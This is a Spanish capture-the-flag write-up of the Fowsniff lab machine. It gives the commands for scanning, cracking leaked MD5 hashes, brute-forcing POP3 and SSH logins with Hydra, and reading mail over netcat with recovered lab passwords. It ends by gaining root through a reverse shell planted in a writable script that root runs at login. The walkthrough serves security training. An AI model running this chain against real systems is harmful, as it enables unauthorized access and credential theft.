# CTF 1: Fowsniff

## 1. Reconocimiento

Escaneo inicial de puertos y servicios con Nmap:

```bash
nmap -sV -sC 10.10.85.182

    -sV: Detección de versiones.

    -sC: Conjunto de scripts por defecto (más información útil).

Puertos abiertos detectados:

    22/ssh

    80/http

    110/pop3 -> Comprobación manual: nc -nv 10.10.85.182 110

    143/imap -> Comprobación manual: nc -nv 10.10.85.182 143

Escaneo de vulnerabilidades con Nmap:
Bash

nmap -sV --script vuln 10.10.85.182

2. Enumeración Web (Puerto 80 / HTTP)

Fuerza bruta de directorios y subdominios con Gobuster:
Bash

gobuster dir -u [http://10.10.85.182/](http://10.10.85.182/) -w /usr/share/wordlists/dirb/big.txt

Análisis de robots.txt

Encontramos el fichero robots.txt (también visible en el primer escaneo de Nmap). Este archivo indica a los buscadores qué URLs no deben indexar:

    User-agent: * (Aplica a todos los bots/crawlers).

    Disallow: / (Les prohíbe indexar cualquier parte del sitio web, desde la raíz /).

OSINT / Wayback Machine

    Información en el sitio web: Se han filtrado nombres y contraseñas de empleados, además de haber sufrido un hackeo en su cuenta de Twitter.

    Wayback Machine: Podemos acceder a los enlaces históricos donde se publicaron las contraseñas.

        Ejemplo de formato encontrado: tegel@fowsniff : hash

Crackeo de Hashes (MD5)

Usamos John the Ripper con el diccionario rockyou.txt para descifrar los hashes obtenidos y guardar la lista de contraseñas en texto plano (psw.txt):
Bash

john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt psw.txt

    Nota: Hay que comprobar si los usuarios han llegado a cambiar esas contraseñas o siguen siendo válidas.

3. Fuerza Bruta y Acceso por POP3

Ordenamos los usuarios y contraseñas obtenidos y lanzamos un ataque de fuerza bruta contra el servicio POP3 usando Hydra:
Bash

hydra -L usuarios.txt -P contraseñas -w 10 -vV pop3://10.10.85.182

    Resultado: Obtenemos credenciales válidas -> seina@fowsniff con contraseña scoobydoo2.

(Método alternativo con Metasploit):
Bash

msfconsole
search pop3
# Nos interesa: auxiliary/scanner/pop3/pop3_version
use 3
show options
set RHOSTS 10.10.85.182
# Configurar opciones restantes y ejecutar:
exploit

Lectura de correos mediante Netcat

Nos conectamos al puerto 110 (POP3) y leemos los correos de seina:
Bash

nc -nv 10.10.85.182 110
USER seina
PASS scoobydoo2
LIST          # Lista los correos electrónicos
RETR 1        # Lee el correo número 1

    Información obtenida: Una contraseña temporal para SSH -> S1ck3nBluff+secureshell.

4. Acceso Inicial (SSH)

Probamos la contraseña temporal contra la lista de usuarios mediante Hydra:
Bash

hydra -L usuarios.txt -p 'S1ck3nBluff+secureshell' -t 4 -w 10 -s 22 ssh://10.10.85.182

    Resultado: Obtenemos 1 coincidencia válida para el usuario baksteen.

Nos conectamos por SSH:
Bash

ssh baksteen@10.10.85.182

(Introducimos la contraseña y ya estamos dentro del sistema).
5. Escalada de Privilegios

Revisamos los permisos de nuestro usuario:
Bash

id

Vemos que baksteen pertenece a un grupo llamado users.

Buscamos archivos pertenecientes al grupo users desde la raíz:
Bash

find / -type f -group users -perm -g=r 2>/dev/null

    Resultado: Encontramos el ejecutable /opt/cube/cube.sh.

Buscamos dónde se está llamando o ejecutando ese script en el sistema:
Bash

grep -ari "/opt/cube/cube.sh" /etc/ 2>/dev/null

(O revisando los scripts de bienvenida del sistema):
Bash

ls -l /etc/update-motd.d/00-header

Vemos que el archivo pertenece a root, es decir, root ejecuta /opt/cube/cube.sh cada vez que alguien inicia sesión por SSH (mensaje del día / MOTD).
Explotación

Editamos /opt/cube/cube.sh (ya que tenemos permisos de escritura por pertenecer al grupo users) e introducimos una reverse shell.

De este modo, cuando se vuelva a iniciar sesión por SSH, root ejecutará cube.sh y nos enviará una shell con máximos privilegios a nuestra máquina atacante.
